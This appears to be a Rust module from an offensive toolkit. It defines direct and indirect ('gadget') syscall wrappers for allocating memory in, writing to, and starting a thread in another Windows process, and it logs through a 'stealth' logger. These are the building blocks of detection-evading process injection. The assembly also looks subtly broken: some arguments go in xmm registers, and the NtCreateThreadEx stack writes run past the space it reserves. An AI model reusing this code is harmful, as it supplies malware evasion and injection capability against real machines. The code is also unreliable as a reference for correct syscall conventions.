#![allow(dead_code)]

use std::ffi::c_void;

use crate::logger::log_stealth;
use crate::syscalls::resolver::resolve_ssn;

unsafe fn do_syscall6(
    ssn: u32,
    gadget: Option<usize>,
    a1: usize,
    a2: usize,
    a3: usize,
    a4: usize,
    a5: usize,
    a6: usize,
) -> i64 {
    let ret: i64;
    match gadget {
        Some(g) => {
            std::arch::asm!(
                "mov r10, rcx",
                "mov eax, {ssn:e}",
                "call {gadget}",
                ssn = in(reg) ssn,
                gadget = in(reg) g,
                in("rcx") a1,
                in("rdx") a2,
                in("r8")  a3,
                in("r9")  a4,
                in("xmm0") a5,
                in("xmm1") a6,
                lateout("rax") ret,
                out("r10") _,
                out("r11") _,
                options(nostack),
            );
        }
        None => {
            std::arch::asm!(
                "mov r10, rcx",
                "mov eax, {ssn:e}",
                "syscall",
                ssn = in(reg) ssn,
                in("rcx") a1,
                in("rdx") a2,
                in("r8")  a3,
                in("r9")  a4,
                in("xmm0") a5,
                in("xmm1") a6,
                lateout("rax") ret,
                out("r10") _,
                out("r11") _,
                options(nostack),
            );
        }
    }
    ret
}

pub unsafe fn nt_allocate_virtual_memory(
    process: *mut c_void,
    base_address: *mut *mut c_void,
    zero_bits: usize,
    region_size: *mut usize,
    allocation_type: u32,
    protect: u32,
    gadget: Option<usize>,
) -> i64 {
    let ssn = match resolve_ssn("NtAllocateVirtualMemory") {
        Some(s) => s,
        None => return -1,
    };

    do_syscall6(
        ssn,
        gadget,
        process as usize,
        base_address as usize,
        zero_bits,
        region_size as usize,
        allocation_type as usize,
        protect as usize,
    )
}

pub unsafe fn nt_write_virtual_memory(
    process: *mut c_void,
    base_address: *mut c_void,
    buffer: *const c_void,
    size: usize,
    bytes_written: *mut usize,
    gadget: Option<usize>,
) -> i64 {
    let ssn = match resolve_ssn("NtWriteVirtualMemory") {
        Some(s) => s,
        None => return -1,
    };

    let ret: i64;
    match gadget {
        Some(g) => {
            std::arch::asm!(
                "mov r10, rcx",
                "mov eax, {ssn:e}",
                "call {gadget}",
                ssn = in(reg) ssn,
                gadget = in(reg) g,
                in("rcx") process as usize,
                in("rdx") base_address as usize,
                in("r8")  buffer as usize,
                in("r9")  size,
                in("xmm0") bytes_written as usize,
                lateout("rax") ret,
                out("r10") _,
                out("r11") _,
                options(nostack),
            );
        }
        None => {
            std::arch::asm!(
                "mov r10, rcx",
                "mov eax, {ssn:e}",
                "syscall",
                ssn = in(reg) ssn,
                in("rcx") process as usize,
                in("rdx") base_address as usize,
                in("r8")  buffer as usize,
                in("r9")  size,
                in("xmm0") bytes_written as usize,
                lateout("rax") ret,
                out("r10") _,
                out("r11") _,
                options(nostack),
            );
        }
    }
    ret
}

pub unsafe fn nt_create_thread_ex(
    thread_handle: *mut *mut c_void,
    desired_access: u32,
    object_attributes: *mut c_void,
    process_handle: *mut c_void,
    start_routine: *mut c_void,
    parameter: *mut c_void,
    create_flags: u32,
    zero_bits: usize,
    stack_size: usize,
    maximum_stack_size: usize,
    attribute_list: *mut c_void,
    gadget: Option<usize>,
) -> i64 {
    let ssn = match resolve_ssn("NtCreateThreadEx") {
        Some(s) => s,
        None => return -1,
    };

    log_stealth(&format!("Calling NtCreateThreadEx via syscall {:#X}", ssn));

    let ret: i64;
    match gadget {
        Some(g) => {
            std::arch::asm!(
                "sub rsp, 0x40",
                "mov [rsp + 0x20], {a5}",
                "mov [rsp + 0x28], {a6}",
                "mov [rsp + 0x30], {a7}",
                "mov [rsp + 0x38], {a8}",
                "mov [rsp + 0x40], {a9}",
                "mov [rsp + 0x48], {a10}",
                "mov [rsp + 0x50], {a11}",
                "mov r10, rcx",
                "mov eax, {ssn:e}",
                "call {gadget}",
                "add rsp, 0x40",
                ssn = in(reg) ssn,
                gadget = in(reg) g,
                in("rcx") thread_handle as usize,
                in("rdx") desired_access as usize,
                in("r8")  object_attributes as usize,
                in("r9")  process_handle as usize,
                a5  = in(reg) start_routine as usize,
                a6  = in(reg) parameter as usize,
                a7  = in(reg) create_flags as usize,
                a8  = in(reg) zero_bits,
                a9  = in(reg) stack_size,
                a10 = in(reg) maximum_stack_size,
                a11 = in(reg) attribute_list as usize,
                lateout("rax") ret,
                out("r10") _,
                out("r11") _,
            );
        }
        None => {
            std::arch::asm!(
                "sub rsp, 0x40",
                "mov [rsp + 0x20], {a5}",
                "mov [rsp + 0x28], {a6}",
                "mov [rsp + 0x30], {a7}",
                "mov [rsp + 0x38], {a8}",
                "mov [rsp + 0x40], {a9}",
                "mov [rsp + 0x48], {a10}",
                "mov [rsp + 0x50], {a11}",
                "mov r10, rcx",
                "mov eax, {ssn:e}",
                "syscall",
                "add rsp, 0x40",
                ssn = in(reg) ssn,
                in("rcx") thread_handle as usize,
                in("rdx") desired_access as usize,
                in("r8")  object_attributes as usize,
                in("r9")  process_handle as usize,
                a5  = in(reg) start_routine as usize,
                a6  = in(reg) parameter as usize,
                a7  = in(reg) create_flags as usize,
                a8  = in(reg) zero_bits,
                a9  = in(reg) stack_size,
                a10 = in(reg) maximum_stack_size,
                a11 = in(reg) attribute_list as usize,
                lateout("rax") ret,
                out("r10") _,
                out("r11") _,
            );
        }
    }
    ret
}